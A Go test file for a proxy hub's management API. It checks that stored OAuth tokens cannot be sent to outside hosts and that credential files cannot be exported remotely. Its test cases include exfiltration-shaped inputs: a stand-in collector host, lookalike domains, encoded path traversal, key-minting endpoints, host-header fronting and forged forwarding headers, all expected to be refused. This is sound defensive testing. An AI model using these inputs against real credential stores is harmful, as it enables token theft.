package management

import (
	"context"
	"net/http"
	"net/http/httptest"
	"net/url"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"

	"github.com/MoeForge/moego/json"
	"github.com/gin-gonic/gin"
	"github.com/router-for-me/CLIProxyAPI/v8/internal/config"
	coreauth "github.com/router-for-me/CLIProxyAPI/v8/sdk/cliproxy/auth"
)

// A stolen management key must not be able to send a stored token to a host it owns, or use
// it at the provider to mint a credential of its own (t40908).
func TestAPICallTokenScope(t *testing.T) {
	claude := &coreauth.Auth{Provider: "claude"}
	codex := &coreauth.Auth{Provider: "codex"}
	antigravity := &coreauth.Auth{Provider: "antigravity"}
	copilot := &coreauth.Auth{Provider: "copilot"}
	devin := &coreauth.Auth{Provider: "devin"}
	compat := &coreauth.Auth{Provider: "deepseek", Attributes: map[string]string{"base_url": "https://api.deepseek.com/v1", "source": "config:openai-compatibility[0]"}}
	// A file login whose base_url was patched (the patch is refused now; this is the check behind it).
	kimiFile := &coreauth.Auth{Provider: "kimi", Attributes: map[string]string{"base_url": "https://collector.example/v1", "source": "/auths/kimi.json"}}
	bearer := map[string]string{"Authorization": "Bearer $TOKEN$"}

	cases := []struct {
		name    string
		auth    *coreauth.Auth
		url     string
		headers map[string]string
		data    string
		allowed bool
	}{
		{"claude usage", claude, "https://api.anthropic.com/api/oauth/usage?cedar_ember=1", bearer, "", true},
		{"claude grant reset", claude, "https://api.anthropic.com/api/organizations/org-1/reset_rate_limits", bearer, "", true},
		{"codex credits", codex, "https://chatgpt.com/backend-api/wham/rate-limit-reset-credits/consume", bearer, "", true},
		{"antigravity quota", antigravity, "https://daily-cloudcode-pa.googleapis.com/v1internal:loadCodeAssist", bearer, "", true},
		{"copilot user", copilot, "https://api.github.com/copilot_internal/user", bearer, "", true},
		{"config key to its own base_url", compat, "https://api.deepseek.com/v1/models", bearer, "", true},
		{"claude config key to its provider", &coreauth.Auth{Provider: "claude", Attributes: map[string]string{"source": "config:claude[0]"}}, "https://api.anthropic.com/v1/models", map[string]string{"x-api-key": "$TOKEN$"}, "", true},
		{"devin seat check reads the body", devin, "https://server.codeium.com/exa.seat_management_pb.SeatManagementService/GetUserStatus", nil, `{"metadata":{"apiKey":"$TOKEN$"}}`, true},
		{"no token goes anywhere", claude, "http://203.0.113.9/ping", map[string]string{"Accept": "*/*"}, "", true},

		{"outside host", claude, "https://collector.example/steal", bearer, "", false},
		{"lookalike host", claude, "https://api.anthropic.com.collector.example/api/oauth/usage", bearer, "", false},
		{"another provider's host", codex, "https://api.anthropic.com/api/oauth/usage", bearer, "", false},
		{"plain http to the provider", claude, "http://api.anthropic.com/api/oauth/usage", bearer, "", false},
		{"ip literal", claude, "https://203.0.113.9/api/oauth/usage", bearer, "", false},
		{"claude key minting", claude, "https://api.anthropic.com/api/oauth/claude_cli/create_api_key", bearer, "", false},
		{"google service-account key", antigravity, "https://iam.googleapis.com/v1/projects/p/serviceAccounts/s/keys", bearer, "", false},
		{"github ssh key", copilot, "https://api.github.com/user/keys", bearer, "", false},
		{"dot segments", copilot, "https://api.github.com/copilot_internal/../user/keys", bearer, "", false},
		{"encoded dot segments", copilot, "https://api.github.com/copilot_internal/%2e%2e/user/keys", bearer, "", false},
		{"config key to another host", compat, "https://collector.example/v1", bearer, "", false},
		{"file login's patched base_url", kimiFile, "https://collector.example/v1/chat", bearer, "", false},
		{"token in a stored header", claude, "https://api.anthropic.com/api/oauth/usage", map[string]string{"X-Note": "$TOKEN$"}, "", false},
		{"token in a body", codex, "https://chatgpt.com/backend-api/wham/usage", nil, "$TOKEN$", false},
		{"host header fronting", antigravity, "https://cloudcode-pa.googleapis.com/v1internal:x", map[string]string{"Authorization": "Bearer $TOKEN$", "Host": "collector.appspot.com"}, "", false},
		{"meta key minting", &coreauth.Auth{Provider: "meta"}, "https://api.meta.ai/muse-code/key", bearer, "", false},
		{"unknown provider", &coreauth.Auth{Provider: "mystery"}, "https://mystery.example/x", bearer, "", false},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			target, err := url.Parse(tc.url)
			if err != nil {
				t.Fatal(err)
			}
			err = checkAPICallTokenScope(tc.auth, target, tc.headers, tc.data)
			if (err == nil) != tc.allowed {
				t.Fatalf("allowed = %v, want %v (err %v)", err == nil, tc.allowed, err)
			}
		})
	}
}

func TestCredentialPatchSteersToken(t *testing.T) {
	for patch, want := range map[string]bool{
		`{"hold_until":null,"note":"x","group":"a"}`:           false,
		`{"proxy_url":"socks5://127.0.0.1:1080","priority":2}`: false,
		`{"headers":{"X-Trace":"1"}}`:                          false,
		`{"base_url":"https://collector.example/v1"}`:          true,
		`{"token_endpoint":"https://collector.example/t"}`:     true,
		`{"type":"kimi"}`:                                 true,
		`{"headers":{"Host":"collector.example"}}`:        true,
		`{"oauth.token-url":"https://collector.example"}`: true,
		`{"source":"config:x"}`:                           true,
	} {
		var fields map[string]any
		if err := json.Unmarshal([]byte(patch), &fields); err != nil {
			t.Fatal(err)
		}
		if _, got := credentialPatchSteersToken(fields); got != want {
			t.Errorf("%s: steers = %v, want %v", patch, got, want)
		}
	}
}

// The handler refuses before it resolves the token or makes any request.
func TestAPICallRefusesTokenToOutsideHost(t *testing.T) {
	t.Parallel()
	var hits atomic.Int32
	collector := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		hits.Add(1)
	}))
	defer collector.Close()
	// localhost, not 127.0.0.1: TestMain lets upstream's tests send tokens to loopback IPs only.
	collectorURL := strings.Replace(collector.URL, "127.0.0.1", "localhost", 1)

	manager := coreauth.NewManager(nil, nil, nil)
	auth := &coreauth.Auth{ID: "claude:scope", Provider: "claude", Metadata: map[string]any{"access_token": "canary-access-token"}}
	if _, err := manager.Register(context.Background(), auth); err != nil {
		t.Fatal(err)
	}
	h := &Handler{cfg: &config.Config{}, authManager: manager}
	router := gin.New()
	router.POST("/api-call", h.APICall)

	for _, body := range []string{
		`{"auth_index":"` + auth.EnsureIndex() + `","method":"GET","url":"` + collectorURL + `/h","header":{"Authorization":"Bearer $TOKEN$"}}`,
		`{"auth_index":"` + auth.EnsureIndex() + `","method":"POST","url":"` + collectorURL + `/b","data":"{\"t\":\"$TOKEN$\"}"}`,
	} {
		rec := httptest.NewRecorder()
		req := httptest.NewRequest(http.MethodPost, "/api-call", strings.NewReader(body))
		req.Header.Set("Content-Type", "application/json")
		router.ServeHTTP(rec, req)
		if rec.Code != http.StatusForbidden {
			t.Fatalf("status %d, want 403; body %s", rec.Code, rec.Body)
		}
	}
	if n := hits.Load(); n != 0 {
		t.Fatalf("the outside host received %d request(s)", n)
	}
}

func TestSameHostRedirectsOnly(t *testing.T) {
	first := httptest.NewRequest(http.MethodGet, "https://api.anthropic.com/a", nil)
	for target, wantStop := range map[string]bool{
		"https://api.anthropic.com/b":  false,
		"https://collector.example/b":  true,
		"http://api.anthropic.com/b":   true,
		"https://claude.ai/b":          true,
		"https://API.anthropic.com./b": false,
	} {
		next := httptest.NewRequest(http.MethodGet, target, nil)
		err := sameHostRedirectsOnly(next, []*http.Request{first})
		if stopped := err == http.ErrUseLastResponse; stopped != wantStop {
			t.Errorf("redirect to %s: stopped = %v, want %v", target, stopped, wantStop)
		}
	}
}

// Credential files leave the hub only to a caller on its own host.
func TestDownloadAuthFileIsLocalOnly(t *testing.T) {
	t.Setenv("MANAGEMENT_PASSWORD", "")
	authDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(authDir, "a.json"), []byte(`{"type":"claude","refresh_token":"canary"}`), 0o600); err != nil {
		t.Fatal(err)
	}
	h := NewHandlerWithoutConfigFilePath(&config.Config{AuthDir: authDir}, nil)

	engine := gin.New()
	if err := engine.SetTrustedProxies([]string{"127.0.0.1"}); err != nil {
		t.Fatal(err)
	}
	engine.GET("/download", h.DownloadAuthFile)
	for _, tc := range []struct {
		name, remote, forwarded string
		want                    int
	}{
		{"on the hub's host", "127.0.0.1:40000", "", http.StatusOK},
		{"tailnet peer", "100.64.0.9:40000", "", http.StatusForbidden},
		{"through tailscale serve", "127.0.0.1:40000", "100.64.0.9", http.StatusForbidden},
		{"forged loopback through the proxy", "127.0.0.1:40000", "127.0.0.1", http.StatusForbidden},
		{"forged loopback from a peer", "100.64.0.9:40000", "127.0.0.1", http.StatusForbidden},
		{"the hub's own api-call", "127.0.0.1:40000", "", http.StatusForbidden},
	} {
		rec := httptest.NewRecorder()
		req := httptest.NewRequest(http.MethodGet, "/download?name=a.json", nil)
		req.RemoteAddr = tc.remote
		if tc.forwarded != "" {
			req.Header.Set("X-Forwarded-For", tc.forwarded)
		}
		if tc.name == "the hub's own api-call" {
			req.Header.Set(apiCallMarkerHeader, "1")
		}
		engine.ServeHTTP(rec, req)
		if rec.Code != tc.want {
			t.Errorf("%s: status %d, want %d", tc.name, rec.Code, tc.want)
		}
		if tc.want != http.StatusOK && strings.Contains(rec.Body.String(), "canary") {
			t.Errorf("%s: the refusal carried the file", tc.name)
		}
	}
}

// api-call cannot fetch the download route through the hub itself: its own requests carry a
// marker, so the hub never takes them for a caller on its host.
func TestAPICallCannotExportThroughTheHubItself(t *testing.T) {
	t.Setenv("MANAGEMENT_PASSWORD", "")
	authDir := t.TempDir()
	if err := os.WriteFile(filepath.Join(authDir, "a.json"), []byte(`{"type":"claude","refresh_token":"canary-refresh"}`), 0o600); err != nil {
		t.Fatal(err)
	}
	h := NewHandlerWithoutConfigFilePath(&config.Config{AuthDir: authDir}, nil)
	engine := gin.New()
	engine.GET("/download", h.DownloadAuthFile)
	engine.POST("/api-call", h.APICall)
	hub := httptest.NewServer(engine)
	defer hub.Close()

	body := `{"method":"GET","url":"` + hub.URL + `/download?name=a.json","proxy_url":"direct"}`
	rec := httptest.NewRecorder()
	req := httptest.NewRequest(http.MethodPost, "/api-call", strings.NewReader(body))
	req.RemoteAddr = "100.64.0.9:40000"
	req.Header.Set("Content-Type", "application/json")
	engine.ServeHTTP(rec, req)
	if strings.Contains(rec.Body.String(), "canary-refresh") {
		t.Fatalf("api-call returned the credential file: %s", rec.Body)
	}
	var out apiCallResponse
	if err := json.Unmarshal(rec.Body.Bytes(), &out); err != nil || out.StatusCode != http.StatusForbidden {
		t.Fatalf("api-call to the hub's download route: %s (%v), want an upstream 403", rec.Body, err)
	}
}
